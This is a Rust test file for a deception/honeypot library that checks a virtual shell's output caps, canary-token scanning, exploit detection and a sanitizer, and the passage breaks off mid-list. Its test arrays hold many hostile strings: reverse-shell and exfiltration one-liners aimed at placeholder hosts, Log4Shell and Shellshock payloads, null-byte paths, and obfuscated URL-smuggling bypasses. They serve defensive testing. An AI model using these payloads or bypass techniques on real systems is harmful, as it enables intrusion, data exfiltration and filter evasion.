use haldir_core::{
    BuiltinResult, CanaryEngine, CanaryId, CanaryKind, CanonicalError, ConfigError,
    DEFAULT_HTTP_API_KEY_SCOPE, DEFAULT_HTTP_ROUTE_SCOPE, DEFAULT_HTTP_SEMANTIC_SCOPE,
    ExploitTrapKind, HaldirConfig, HttpConfig, KeyRing, MAX_CHAIN_SEGMENTS,
    MAX_SHELL_OUTPUT_BYTES, PassiveOnlySanitizer, VirtualFs, compute_http_fingerprint,
    contains_encoded_or_raw_null, detect_exploit_with_source_iter, normalize_path,
    normalize_path_cow,
};

const TEST_ORIGIN: &str = "http://127.0.0.1:8080";

fn test_secret(seed: u8) -> [u8; 32] {
    let mut out = [0u8; 32];
    for (i, b) in out.iter_mut().enumerate() {
        *b = seed.wrapping_add(i as u8).wrapping_mul(29);
    }
    out
}

#[test]
fn test_vfs_four_stage_cat_amplification_capped_at_64kib() {
    assert_eq!(MAX_SHELL_OUTPUT_BYTES, 64 * 1024);
    assert_eq!(MAX_CHAIN_SEGMENTS, 16);
    assert_eq!(haldir_core::vfs::MAX_SHELL_OUTPUT_BYTES, 64 * 1024);
    assert_eq!(haldir_core::vfs::MAX_CHAIN_SEGMENTS, 16);

    let mut vfs = VirtualFs::with_ubuntu_seed("canary-secret", "semantic-nonce");
    let mut cwd = "/home/deploy".to_owned();

    // Classic exponential pipeline amplification bomb: 1 -> 20 -> 400 -> 8000 copies of /etc/passwd.
    let repeat_dash = vec!["-"; 20].join(" ");
    let bomb = format!(
        "cat /etc/passwd | cat {repeat_dash} | cat {repeat_dash} | cat {repeat_dash}"
    );
    let BuiltinResult::Handled(out) = vfs.execute_builtin(&mut cwd, &bomb) else {
        panic!("4-stage cat pipeline must be handled in Tier 0");
    };
    assert_eq!(out.exit_code, 0);
    assert!(
        out.stdout.len() <= MAX_SHELL_OUTPUT_BYTES,
        "pipeline stdout exceeded cap: {} > {}",
        out.stdout.len(),
        MAX_SHELL_OUTPUT_BYTES
    );
    assert_eq!(out.stdout.len(), MAX_SHELL_OUTPUT_BYTES);
    assert!(out.stderr.len() <= MAX_SHELL_OUTPUT_BYTES);

    // Multi-byte UTF-8 file repeated across cat args truncates cleanly on char boundaries.
    let utf8_chunk = "€".repeat(12_000); // 36,000 bytes (< 64 KiB VFS file limit)
    vfs.apply_deltas(&[haldir_core::VfsDelta::WriteFile {
        path: "/tmp/utf8.txt".to_owned(),
        content: utf8_chunk,
    }])
    .expect("seed utf8 file");

    let BuiltinResult::Handled(cat_utf8) =
        vfs.execute_builtin(&mut cwd, "cat /tmp/utf8.txt /tmp/utf8.txt /tmp/utf8.txt")
    else {
        panic!("cat utf8 handled");
    };
    assert!(cat_utf8.stdout.len() <= MAX_SHELL_OUTPUT_BYTES);
    assert!(cat_utf8.stdout.len() >= MAX_SHELL_OUTPUT_BYTES - 3);
    assert!(cat_utf8.stdout.chars().all(|c| c == '€'));

    // grep / head / tail / ls / find / echo also respect MAX_SHELL_OUTPUT_BYTES.
    let BuiltinResult::Handled(grep_out) = vfs.execute_builtin(
        &mut cwd,
        "grep € /tmp/utf8.txt /tmp/utf8.txt /tmp/utf8.txt",
    ) else {
        panic!("grep handled");
    };
    assert!(grep_out.stdout.len() <= MAX_SHELL_OUTPUT_BYTES);

    let BuiltinResult::Handled(head_out) = vfs.execute_builtin(
        &mut cwd,
        "head -n 100 /tmp/utf8.txt /tmp/utf8.txt /tmp/utf8.txt",
    ) else {
        panic!("head handled");
    };
    assert!(head_out.stdout.len() <= MAX_SHELL_OUTPUT_BYTES);

    let BuiltinResult::Handled(tail_out) = vfs.execute_builtin(
        &mut cwd,
        "tail -n 100 /tmp/utf8.txt /tmp/utf8.txt /tmp/utf8.txt",
    ) else {
        panic!("tail handled");
    };
    assert!(tail_out.stdout.len() <= MAX_SHELL_OUTPUT_BYTES);

    let huge_echo = format!("echo {}", "A".repeat(MAX_SHELL_OUTPUT_BYTES + 4096));
    let BuiltinResult::Handled(echo_out) = vfs.execute_builtin(&mut cwd, &huge_echo) else {
        panic!("echo handled");
    };
    assert_eq!(echo_out.stdout.len(), MAX_SHELL_OUTPUT_BYTES);

    // Many missing targets must also cap stderr.
    let many_missing = (0..2500)
        .map(|i| format!("/nonexistent-very-long-path-segment-{i}"))
        .collect::<Vec<_>>()
        .join(" ");
    let BuiltinResult::Handled(ls_err) = vfs.execute_builtin(&mut cwd, &format!("ls {many_missing}"))
    else {
        panic!("ls handled");
    };
    assert!(ls_err.stderr.len() <= MAX_SHELL_OUTPUT_BYTES);
}

#[test]
fn test_canonical_null_byte_prescan_beats_malformed_and_overlong() {
    let overlong_with_null = format!("/{}/%00", "a".repeat(5000));
    let overlong_with_double_null = format!("/{}/%2500", "a".repeat(5000));
    let overlong_clean = format!("/{}/ok", "a".repeat(5000));

    for null_path in [
        "/%ZZ/%00",
        "/%ZZ/%2500",
        "/%ZZ/%252500",
        "/%ZZ/%25252500",
        "/%ZZ/%2525252500",
        "/%2500",
        "/%252500",
        "/%25252500",
        "/%25%30%30",
        "/%ZZ/\0/admin",
        overlong_with_null.as_str(),
        overlong_with_double_null.as_str(),
    ] {
        assert!(
            contains_encoded_or_raw_null(null_path),
            "expected pre-scan match for {null_path:?}"
        );
        assert_eq!(
            normalize_path(null_path),
            Err(CanonicalError::NullByte),
            "normalize_path failed to return NullByte for {null_path:?}"
        );
        assert_eq!(
            normalize_path_cow(null_path),
            Err(CanonicalError::NullByte),
            "normalize_path_cow failed to return NullByte for {null_path:?}"
        );
    }

    assert!(!contains_encoded_or_raw_null(&overlong_clean));
    assert!(matches!(
        normalize_path(&overlong_clean),
        Err(CanonicalError::TooLong { .. })
    ));
    assert_eq!(
        normalize_path("/%ZZ/ok"),
        Err(CanonicalError::InvalidPercentEncoding)
    );
}

#[test]
fn test_canary_scan_raw_uri_segments_catches_malformed_and_overlong_paths() {
    let engine = CanaryEngine::new(KeyRing::new(1, test_secret(7), Vec::new()), Vec::new());
    let route_id = CanaryId([1, 0, 0, 0, 0, 0, 0, 1]);
    let semantic_id = CanaryId([1, 0, 0, 0, 0, 0, 0, 2]);
    let api_id = CanaryId([1, 0, 0, 0, 0, 0, 0, 3]);

    let route_tok = engine.mint_stateless(CanaryKind::Route, route_id, DEFAULT_HTTP_ROUTE_SCOPE);
    let semantic_tok =
        engine.mint_stateless(CanaryKind::SemanticNonce, semantic_id, DEFAULT_HTTP_SEMANTIC_SCOPE);
    let api_tok = engine.mint_stateless(CanaryKind::ApiKey, api_id, DEFAULT_HTTP_API_KEY_SCOPE);

    // Malformed percent encoding `/%ZZ/<token>` fails canonicalization but raw scan catches both.
    let malformed_route = format!("/%ZZ/{route_tok}");
    assert_eq!(
        normalize_path(&malformed_route),
        Err(CanonicalError::InvalidPercentEncoding)
    );
    let m_route = engine
        .scan_raw_uri_segments(&malformed_route, None)
        .expect("raw segment scan must catch route canary in malformed path");
    assert_eq!(m_route.canary_id, route_id);
    assert_eq!(m_route.kind, CanaryKind::Route);

    let malformed_sem = format!("/%ZZ/prefix-{semantic_tok}");
    let m_sem = engine
        .scan_raw_uri_segments(&malformed_sem, None)
        .expect("raw segment scan must catch semantic canary in malformed path");
    assert_eq!(m_sem.canary_id, semantic_id);
    assert_eq!(m_sem.kind, CanaryKind::SemanticNonce);

    // Overlong (>4096 bytes) path fails canonicalization with TooLong, raw scan catches token within 8 KiB.
    let overlong_route = format!("/{}/{route_tok}", "a".repeat(5000));
    assert!(matches!(
        normalize_path(&overlong_route),
        Err(CanonicalError::TooLong { .. })
    ));
    let m_overlong = engine
        .scan_raw_uri_segments(&overlong_route, None)
        .expect("raw segment scan must catch route canary in >4096-byte path");
    assert_eq!(m_overlong.canary_id, route_id);

    // Overlong path with query API key canary still catches the query canary.
    let overlong_clean = format!("/{}", "a".repeat(9000));
    let query = format!("k={api_tok}");
    let m_query = engine
        .scan_raw_uri_segments(&overlong_clean, Some(&query))
        .expect("raw segment scan must catch query canary alongside >8 KiB path");
    assert_eq!(m_query.canary_id, api_id);
    assert_eq!(m_query.kind, CanaryKind::ApiKey);

    // Benign malformed/overlong input returns None cleanly.
    assert_eq!(
        engine.scan_raw_uri_segments(&format!("/%ZZ/{}", "x/".repeat(200)), Some("a=1")),
        None
    );
}

#[test]
fn test_passive_only_sanitizer_blocks_wave1_bypasses_and_allows_benign() {
    let rejected = [
        // Apostrophe / quote separator suppression bypasses.
        "it's ok;bash -i",
        "\"ok;nc -e /bin/sh\"",
        "don't stop | sh -i",
        "it's ok&bash -i",
        // Attached short flags and netcat exec variants.
        "python3 -c'import socket;s=socket.socket()'",
        "python3 -uc'import socket'",
        "python3 -c'import os;import socket'",
        "nc -e'/bin/sh'",
        "nc -c /bin/sh",
        "nc -c'/bin/sh'",
        "nc --sh-exec /bin/sh",
        "netcat -e /bin/sh 198.51.100.1 4444",
        // WHATWG backslash scheme variants.
        r"https:/\evil.example/x",
        r"http:\\evil.example/x",
        r"http:\evil.example/x",
        r"https:\evil.example/x",
        r"ws:\evil.example/x",
        r"wss:/\evil.example/x",
        r"ftp:\evil.example/x",
        r"gopher:\evil.example/x",
        // Protocol-relative off-origin URLs.
        "//evil.example/payload.js",
        r#"<script src="//evil.example/payload.js"></script>"#,
        "//198.51.100.1/x",
        "//[2001:db8::1]/x",
        "//127.0.0.1:9999/wrong-port",
        "//127.0.0.1/missing-nondefault-port",
        "//127.0.0.1:8080@evil.example/trick",
        // HTML entity and \xXX hex escape obfuscations.
        "https&#x3a;&#x2f;&#x2f;evil.example/x",
        "http&#58;//evil.example/x",
        "https&colon;&sol;&sol;evil.example/x",
        r"\x68ttp://evil.example/x",
        r"http\x3a\x2f\x2fevil.example/x",
        r"\x6ecat 198.51.100.1 4444",
    ];

    for payload in rejected {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "expected PassiveOnlySanitizer to reject {payload:?}"
        );
    }

    let allowed = [
        "// comment",
        "// ACTIVE DECEPTION",
        "//TODO: review staging metrics",
        "<!DOCTYPE html PUBLIC \"-//W3C//DTD HTML 4.01//EN\">",
        "it's fine",
        "don't worry",
        "it's fine; don't worry about staging cache",
        "Verify shard at http://127.0.0.1:8080/api/v2/ok before finishing.",
        "Load asset from //127.0.0.1:8080/assets/app.js",
        r#"{"path":"/api//v1.0/items","win":"windows:\system32","note":"it's ok"}"#,
    ];

    for payload in allowed {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_ok(),
            "expected PassiveOnlySanitizer to allow benign payload {payload:?}"
        );
    }

    // Same-origin protocol-relative URL without explicit port allowed when origin uses default port.
    assert!(
        PassiveOnlySanitizer::sanitize(
            r#"<link href="//example.com/app.css">"#,
            "https://example.com"
        )
        .is_ok()
    );

    // Linear-time stress check (previously quadratic in repeated command tokens).
    let repeated_nc = "nc ".repeat(10_000);
    assert!(PassiveOnlySanitizer::sanitize(&repeated_nc, TEST_ORIGIN).is_ok());
}

#[test]
fn test_passive_only_sanitizer_blocks_wave_a_reaudit_h1_and_m4_bypasses() {
    let rejected = [
        // H1: WHATWG ASCII tab/CR/LF obfuscation inside scheme, colon, and slashes.
        "<a href=\"ht\ttp://evil.com/x\">",
        "https\n://evil.com/x",
        "http:\r\n//evil.com/x",
        "http:\t//evil.com/x",
        "http:/\n/evil.com/x",
        "ws\t://127.0.0.1:8080/x",
        // H1: Lenient HTML numeric entities (omitted `;`, leading zeros, hex/dec, entity slashes).
        "<a href=\"&#104ttp://evil.com\">",
        "<a href=\"&#x68ttp://evil.com\">",
        "<a href=\"http&#58//evil.com\">",
        "<a href=\"&#0000000000000000104;ttp://evil.com\">",
        "<a href=\"&#x00000000000000068ttp://evil.com\">",
        "<a href=\"&#92;&#47;evil.com/x\">",
        "<a href=\"&#92;&#92;evil.com/x\">",
        // H1: Protocol-relative multi-slash / mixed-slash / decimal & hex IPv4 hosts.
        "///evil.com/x",
        r"/\evil.com/x",
        r"\\evil.com/x",
        r"\/evil.com/x",
        r"\\\\evil.com/x",
        "//3325256705/x",
        "//0xc6336401/x",
        // M4: socat exec/system, versioned python, pwsh + abbreviated PowerShell flags, zsh/dash/ksh.
        "socat tcp:198.51.100.1:4444 exec:/bin/sh",
        "socat TCP4:198.51.100.1:4444 SYSTEM:/bin/sh",
        "python3.11 -c 'import socket; s=socket.socket()'",
        "python3.12 -u -c 'import socket'",
        "python2.7 -c'import socket'",
        "pwsh -enc SQBFAFgA",
        "pwsh.exe -encodedcommand SQBFAFgA",
        "powershell -e SQBFAFgA",
        "powershell -ec SQBFAFgA",
        "powershell -en SQBFAFgA",
        "zsh -i",
        "dash -i",
        "ksh -i",
        "/bin/zsh -l -i",
        "dash -c 'cat /dev/tcp'",
    ];

    for payload in rejected {
        assert!(
            PassiveOnlySanitizer::sanitize(payload, TEST_ORIGIN).is_err(),
            "expected PassiveOnlySanitizer to reject Wave A bypass {payload:?}"
        );
    }

    // H1: Tab/newline authority continuation smuggling on allowed origin.
    let allowed_origin = "https://allowed.example";
    for smuggled in [
        "https://allowed.example\t@evil.com/x",
        "https://allowed.example\n.evil.com/x",
        "https://allowed.example\r\n:9999/x",
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(smuggled, allowed_origin).is_err(),
            "expected PassiveOnlySanitizer to reject authority smuggling {smuggled:?}"
        );
    }

    // Benign inputs MUST continue to pass without false positives.
    for benign in [
        "https://allowed.example/page\nnext line",
        "https://allowed.example\nnext line",
        "// normal JS comment",
        "// ACTIVE DECEPTION",
        "/* path */ /api/v2/audit",
        "socat -v tcp-l:8080,fork tcp:127.0.0.1:80",
        "python3.11 --version",
        "pwsh -version",
        "zsh -c 'echo ok'",
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, allowed_origin).is_ok(),
            "expected PassiveOnlySanitizer to allow benign payload {benign:?}"
        );
    }
}

#[test]
fn test_detect_exploit_with_source_iter_handles_more_than_thirty_headers() {
    let mut headers: Vec<(&str, &str)> = (0..32)
        .map(|_| ("User-Agent", "Mozilla/5.0 (compatible; benign-client/1.0)"))
        .collect();
    headers.push(("User-Agent", "${jndi:ldap://192.0.2.1/exp}"));

    assert_eq!(
        detect_exploit_with_source_iter("/api/v1/items", headers.iter().copied()),
        Some((ExploitTrapKind::Log4ShellJndi, true))
    );

    let mut non_ua_headers: Vec<(&str, &str)> = (0..35)
        .map(|_| ("User-Agent", "Mozilla/5.0"))
        .collect();
    non_ua_headers.push(("X-Custom-Header", "() { :;}; echo hi"));
    assert_eq!(
        detect_exploit_with_source_iter("/api/v1/items", non_ua_headers.iter().copied()),
        Some((ExploitTrapKind::Shellshock, false))
    );
}

#[test]
fn test_http_config_max_connections_per_ip_default_and_validation() {
    let default_http = HttpConfig::default();
    assert_eq!(default_http.max_connections_per_ip, 64);

    let default_cfg = HaldirConfig::from_toml("").expect("default TOML validates");
    assert_eq!(default_cfg.http.max_connections_per_ip, 64);

    let custom_cfg = HaldirConfig::from_toml("[http]\nmax_connections_per_ip = 128\n")
        .expect("positive max_connections_per_ip validates");
    assert_eq!(custom_cfg.http.max_connections_per_ip, 128);

    let zero_err = HaldirConfig::from_toml("[http]\nmax_connections_per_ip = 0\n")
        .expect_err("zero max_connections_per_ip must fail closed");
    assert_eq!(
        zero_err,
        ConfigError::InvalidValue {
            field: "http.max_connections_per_ip",
            reason: "must be > 0",
        }
    );
}

#[test]
fn test_http_fingerprint_ignores_hop_by_hop_connection_and_client_ip_headers() {
    let baseline = compute_http_fingerprint(
        "GET",
        &["Host", "Accept", "User-Agent"],
        Some("Mozilla/5.0"),
        Some("t13d1516h2_8daaf6152771_e5627efa2ab1"),
    );

    // Persistent keep-alive vs Connection: close vs Keep-Alive vs hop-by-hop headers.
    let with_keep_alive = compute_http_fingerprint(
        "GET",
        &["Host", "Connection", "Keep-Alive", "Accept", "User-Agent"],
        Some("Mozilla/5.0"),
        Some("t13d1516h2_8daaf6152771_e5627efa2ab1"),
    );
    let with_close = compute_http_fingerprint(
        "POST",
        &["Connection", "Host", "Accept", "User-Agent"],
        Some("Mozilla/5.0"),
        Some("t13d1516h2_8daaf6152771_e5627efa2ab1"),
    );
    let with_all_hop_by_hop = compute_http_fingerprint(
        "GET",
        &[
            "Host",
            "connection",
            "keep-alive",
            "te",
            "TRAILER",
            "Upgrade",
            "Proxy-Connection",
            "X-Haldir-Client-Ip",
            "Accept",
            "User-Agent",
        ],
        Some("Mozilla/5.0"),
        Some("t13d1516h2_8daaf6152771_e5627efa2ab1"),
    );

    assert_eq!(baseline, with_keep_alive);
    assert_eq!(baseline, with_close);
    assert_eq!(baseline, with_all_hop_by_hop);
}

#[test]
fn test_passive_only_sanitizer_wp_html_entities_and_escapes() {
    let clean_wp = r#"<link rel="stylesheet" id="dashicons-css" href="/wp-includes/css/dashicons.min.css?ver=6.5&amp;rev=1"><div class="publish">environment pythonic a&b=c \n ok</div>"#;
    let safe = PassiveOnlySanitizer::sanitize(clean_wp, TEST_ORIGIN)
        .expect("clean WordPress HTML must pass sanitizer");
    assert_eq!(safe.as_str(), clean_wp);

    let all_lower_clean = "hello world & foo=bar \\z stylesheet dashicons publish";
    assert_eq!(
        PassiveOnlySanitizer::sanitize(all_lower_clean, TEST_ORIGIN)
            .expect("lowercase benign payload must pass")
            .as_str(),
        all_lower_clean
    );

    // Obfuscated attacks across HTML entities, JSON escapes, and command segments.
    for attack in [
        "python3 -c 'import socket'",
        "env | nc 198.51.100.1 4444",
        r"&#112;ython3 -c 'import \x73ocket'",
        r"http&#x3a;&#x2f;&#x2f;evil.example/x",
        r"ht\u0074p:\/\/evil.example\/x",
        "env&nbsp;|&nbsp;sh",
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(attack, TEST_ORIGIN).is_err(),
            "expected attack to be rejected: {attack:?}"
        );
    }
}

#[test]
fn test_canary_mint_stateless_bytes_matches_mint_stateless() {
    let engine = CanaryEngine::new(KeyRing::new(3, test_secret(42), Vec::new()), Vec::new());
    let id = CanaryId([9, 8, 7, 6, 5, 4, 3, 2]);
    let expected = engine.mint_stateless(CanaryKind::SemanticNonce, id, DEFAULT_HTTP_SEMANTIC_SCOPE);
    let actual = engine
        .mint_stateless_bytes(CanaryKind::SemanticNonce, id, DEFAULT_HTTP_SEMANTIC_SCOPE)
        .expect("mint_stateless_bytes succeeds");
    assert_eq!(actual.as_slice(), expected.as_bytes());
    assert_eq!(
        engine.verify_stateless(CanaryKind::SemanticNonce, &expected, DEFAULT_HTTP_SEMANTIC_SCOPE),
        Some(id)
    );
}

const SHOP_ORIGIN: &str = "https://shop.example.com";

fn accepted_for_shop<'a>(payloads: &[&'a str]) -> Vec<&'a str> {
    payloads
        .iter()
        .copied()
        .filter(|p| PassiveOnlySanitizer::sanitize(p, SHOP_ORIGIN).is_ok())
        .collect()
}

#[test]
fn test_sanitizer_reads_protocol_relative_hosts_like_a_browser() {
    let accepted = accepted_for_shop(&[
        "<a href=\"//@evil.test/x\">",
        "//:80@evil.test/x",
        "//user:pw@3325256705/x",
        "<a href=\"//%65vil.test/x\">",
        "//evil%2Etest/x",
        "//%C3%A9vil.test/x",
        "<a href=\"//évil.test/x\">",
        "//evil\u{3002}test/x",
        "//evil\u{ff0e}test/x",
        "//evil\u{ff61}test/x",
        "//evil\u{2024}test/x",
        "//_evil.test/x",
        "//-evil.test/x",
        // A URL parser drops tabs and line breaks wherever they are in an attribute value.
        "<a href=\"/\t/evil.test/x\">",
        "<a href='/\r\n/evil.test/x'>",
        "<a href=\"//\tevil.test/x\">",
        "<script src=\"//evil\t.test/x\">",
        "<script src=\"//evil.te\nst/x\">",
        "<a href=\" /\t/evil.test/x\">",
        "<a href=\"//shop.example.com\t.evil.test/x\">",
        "<a href=\"//shop.example.com\nevil.test/x\">",
    ]);
    assert_eq!(accepted, Vec::<&str>::new(), "off-origin URLs passed the sanitizer");
}

#[test]
fn test_sanitizer_reads_the_whole_authority_of_a_quoted_value() {
    // In a quoted value only a slash, `?`, `#` or the closing quote ends the authority.
    let accepted = accepted_for_shop(&[
        "<a href=\"//,@evil.test/x\">",
        "<a href=\"//shop.example.com;@evil.test/x\">",
        "<a href=\"//shop.example.com'@evil.test/x\">",
        "<a href='//shop.example.com\"@evil.test/x'>",
        "<a href=\"//shop.example.com)}`,.evil.test/x\">",
        "<a href=\"//shop.example.com @evil.test/x\">",
        "<a href=\"//evil\t.test \">",
        "<a href=//evil&Tab;.test/x>",
        "<a href=//,@evil.test/x>",
        "<style>a{background:url(//,@evil.test/x)}</style>",
        r#"{"u":"//shop.example.com;@evil.test/x"}"#,
        // Named entities that stay in the text are part of the host too.
        "<a href=\"//evil&shy;.test/x\">",
        "<a href=\"//&shy;evil.test/x\">",
        "<a href=\"//&eacute;vil.test/x\">",
        "<a href=\"//&lsqb;2001:db8::1]/x\">",
        "<a href=\"//&lbrack;2001:db8::1]/x\">",
        // Blanks after the opening quote are dropped as well.
        "<a href = \" /\t/evil.test/x\">",
        "{\"u\": \" /\\t/evil.test/x\"}",
    ]);
    assert_eq!(accepted, Vec::<&str>::new(), "off-origin URLs passed the sanitizer");

    for benign in [
        "<a href=\"//shop.example.com\">",
        "<style>a{background:url(//shop.example.com);color:red}</style>",
        "'//shop.example.com'.split('.')",
        "[\"//shop.example.com\",\"a.b\"]",
        // XPath: a bracket cannot be in a host, so no browser opens these.
        "tree.xpath(\"//div[@class='a.b']\")",
        "tree.xpath(\"//a[contains(@href,'page.html')]\")",
        // An unquoted value ends at a blank.
        "ASSET_HOST=//shop.example.com\nDB_HOST=db\n",
        "call(//first\n\tobj.field)",
        "x =//note\nfoo.bar()",
        // Comments in source code that is sent as a JSON string.
        r#"{"content":"//config\nmodule.exports = {}"}"#,
        r#"{"content":"// Author: ops@corp.example\n// License: MIT\n"}"#,
        r#"{"content":"// Maintainer: ops@corp.example\nconst a = 1;"}"#,
        r#"{"content":"//TODO, see b.c\nfoo"}"#,
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, SHOP_ORIGIN).is_ok(),
            "benign text must keep passing: {benign:?}"
        );
    }
}

#[test]
fn test_sanitizer_url_checks_keep_benign_slash_text() {
    for benign in [
        "//@ts-ignore",
        "//%s",
        "//%d.%d",
        "//è necessario",
        "// see README.md",
        "//--------",
        "foo(); //chain\n\t.bar()",
        "/\n/srv.bak\n",
        "ls /\n/etc/hosts\n/srv/data.db",
        "<a href=\"//shop.example.com/x\">",
        "<a href=\"//shop.example.com\n/x\">",
        "https://shop.example.com/a//b.c",
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, SHOP_ORIGIN).is_ok(),
            "benign text must keep passing: {benign:?}"
        );
    }
}

#[test]
fn test_sanitizer_decodes_blank_and_punctuation_entities_and_json_blanks() {
    let accepted = accepted_for_shop(&[
        "<a href=\"ht&Tab;tp://evil.test/x\">",
        "<a href=\"h&NewLine;ttps://evil.test/x\">",
        "<a href=\"//evil&period;test/x\">",
        "<a href=\"//&commat;evil.test/x\">",
        "<a href=\"//&percnt;65vil.test/x\">",
        "<a href=\"//&lowbar;evil.test/x\">",
        "<a href=\"/&Tab;/evil.test/x\">",
        "<a href=/&Tab;/evil.test/x>",
        "<a href=\"ht&amp;Tab;tp://evil.test/x\">",
        r#"{"u":"ht\ttp://evil.test/x"}"#,
        r#"{"u":"ht\ntp:\/\/evil.test/x"}"#,
        r#"{"u":"ht\rtp://evil.test/x"}"#,
        r#"{"u":"/\t/evil.test/x"}"#,
        r#"{"text":"see\nhttps://evil.test/x"}"#,
        r#"{"cmd":"ok\nnc -e /bin/sh 198.51.100.1 4444"}"#,
    ]);
    assert_eq!(accepted, Vec::<&str>::new(), "encoded blanks hid an off-origin URL");

    for benign in [
        r"a&b=c \n ok",
        r"C:\temp\new",
        r"C:\\temp\\new\\readme.txt",
        r#"{"next":"https://shop.example.com\nnext line"}"#,
        r#"{"log":"first line\n\tsecond line\r\n"}"#,
        "50&percnt; off &lpar;today&rpar; &num;1&quest;",
    ] {
        assert!(
            PassiveOnlySanitizer::sanitize(benign, SHOP_ORIGIN).is_ok(),
            "benign text must keep passing: {benign:?}"
        );
    }
}

#[test]
fn test_sanitizer_reads_the_whole_authority_of_a_full_url() {
    let padded = format!("https://shop.example.com;{}@evil.test/x", "a".repeat(5_000));
    let accepted = accepted_for_shop(&[
        // Running text: the punctuation that ends a sentence is part of the URL when more follows.
        "https://shop.example.com;@evil.test/x",
        "https://shop.example.com,.evil.test/x",
        "Visit https://shop.example.com,cdn.evil.test/x today",
        "https://shop.example.com)@evil.test/x",
        "https://shop.example.com]@evil.test:8443/x",
        "https://shop.example.com}user:pw@evil.test",
        "https://shop.example.com'@evil.test/x",
        "https://shop.example.com`@evil.test/x",
        "https://shop.example.com:443,@evil.test/x",
        "https://shop.example.com;@%65vil.test/x",
        "https://shop.example.com,%2eevil%2etest/x",
        "https://shop.example.com,。evil。test/x",
        "https://shop.example.com;@3325256705/x",
        // Padding between the two hosts does not matter to a URL parser.
        &padded,
        // Attribute, CSS, script and JSON values.
        "<a href=\"https://shop.example.com;@evil.test/x\">",
        "<a href=\"https://shop.example.com @evil.test/x\">",
        "<a href='https://shop.example.com\"@evil.test/x'>",
        "<a href=https://shop.example.com,.evil.test/x>",
        "<a href=https://shop.example.com<@evil.test/x>",
        "<a href=\"https://shop.example.com\tevil.test/x\">",
        "<a href=\"https://shop.example.com\tpany/x\">",
        "<a href=\"https:shop.example.com\r\nmunity?x\">",
        "<img srcset=\"/a.png 1x, https://shop.example.com;@evil.test/b.png 2x\">",
        "<meta http-equiv=\"refresh\" content=\"0;url=https://shop.example.com;@evil.test/\">",
        // The URL of a refresh reaches to the end of the attribute, blanks and line breaks included.
        "<meta http-equiv=\"refresh\" content=\"0;url=https://shop.example.com @evil.test/\">",
        "<meta http-equiv='refresh' content='0.5 , URL = https://shop.example.com @evil.test/'>",
        "<meta http-equiv=\"refresh\" content=\"3; https://shop.example.com\tpany.test/\">",
        "<meta http-equiv=\"refresh\" content=\"0;url=//shop.example.com @evil.test/\">",
        "<meta http-equiv=\"refresh\" content=\"0;url=https: @evil.test/\">",
        "<style>a{background:url(https://shop.example.com;@evil.test/x)}</style>",
        "fetch(`https://shop.example.com;@evil.test/x`)",
        r#"{"u":"https://shop.example.com;@evil.test/x"}"#,
        r#"{"u":"https:\/\/shop.example.com,.evil.test\/x"}"#,
    ]);
    assert_eq!(accepted, Vec::<&str>::new(), "off-origin URLs passed the sanitizer");
}

#[test]
fn test_sanitizer_reads_a_web_scheme_without_slashes_as_a_url() {
    let padded = format!("https:{}@evil.test/x", "a".repeat(5_000));
    let accepted = accepted_for_shop(&[
        "https:evil.test/x",
        "http:evil.test/x",
        "HTTPS:evil.test",
        "wss:evil.test/x",
        "ftp:evil.test/x",
        "http:3325256705/x",
        "https:[2001:db8::1]/x",
        "https:%65vil.test/x",
        "https:@evil.test/x",
        "https:;@evil.test/x",
        "https:/;@evil.test/x",
        "https:shop.example.com;@evil.test/x",
        // A wildcard DNS record answers for any label in front of the domain.
        "https:=x.evil.test/x",
        "http:$x.evil.test/x",
        "https:x=.evil.test/x",
        // The second URL stands in the text that the first one already covers.
        "https://shop.example.com;x@$https:$y.evil.test/x",
        &padded,
        "<a href=\"https:evil.test/x\">",
        "<a href=\"https:\tevil.test/x\">",
        "<a href=\"ht\ntps:evil.test/x\">",
        "<a href=\"https: @evil.test/x\">",
        "<a href=\"https:a@;x.evil.test/x\">",
        "https:3325256705:/x",
        "https:%33325256705./x",
        // A dot at the end names the root of the DNS and changes nothing.
        "http:3325256705./x",
        "<a href=\"//3325256705./x\">",
        "<a href=\"//a@3325256705:/x\">",
        "<a href=\"//=x.evil.test./x\">",
        "https:;%2eevil.test%2e/x",
        "https://shop.example.com,.evil.test%2e/x",
        "https:$x.evil.test.:443/x",
        "https:;https:3325256705:/x",
        "https://shop.example.com;@evil.test,https://shop.example.com/x",
        "<a href=\"//=x.evil.test/x\">",
        "<a href=\"//a@;x.evil.test/x\">",
        "<a href=\"https&colon;evil.test/x\">",
        r#"{"u":"http:evil.test/x"}"#,
    ]);
    assert_eq!(accepted, Vec::<&str>::new(), "off-origin URLs passed the sanitizer");
}

#[test]
fn test_sanitizer_full_url_checks_keep_benign_text() {
    for benign in [
        "See https://shop.example.com, https://shop.example.com/help; then (https://shop.example.com).",
        "[home](https://shop.example.com). Mail ops@corp.example",
        "[a](https://shop.example.com),[ops@corp.example](mailto:ops@corp.example)",
        "<https://shop.example.com>, ops@corp.example",
        "<p>https://shop.example.com<br>ops@corp.example</p>",
        "https://shop.example.com,https://shop.example.com:443",
        "CORS_ORIGINS=https://shop.example.com,https://shop.example.com/b",
        "['https://shop.example.com','ops@corp.example','a.b.c']",
        "'https://shop.example.com'.split('.')",
        "`https://shop.example.com`,`ops@corp.example`",
        "\"see https://shop.example.com\"@en .",
        r#"{"note":"see https://shop.example.com","mail":"ops@corp.example"}"#,
        r#"{"content":"https://shop.example.com\nhttps://shop.example.com/b\nThanks"}"#,
        r#"{"content":"https://shop.example.com\nThanks"}"#,
        "<a href=\"https://shop.example.com\n/x\">",
        "Content-Type: https://shop.example.com;charset=utf-8",
        "https://shop.example.com,1.5",
        "a{background:url(https://shop.example.com);color:red}@media print{b{color:red}}",
        "<meta http-equiv=\"refresh\" content=\"5;url=https://shop.example.com/a b\"> ops@corp.example",
        "<meta http-equiv=\"refresh\" content=\"5; url=//shop.example.com\">",
        // A scheme name, not a URL.
        "https:shop.example.com/x",
        "http: 8080",
        "ports: http:8080, https:443",
        "http:\n  listen: 192.0.2.1",
        "http:\nserver.port: 80",
        "<http:binding verb=\"GET\"/>",
        "scope http:route or http:api_key",
        "Protocols: ftp:, http:, https:",
        r#"{"protocol":"https:","host":"db.corp.example"}"#,
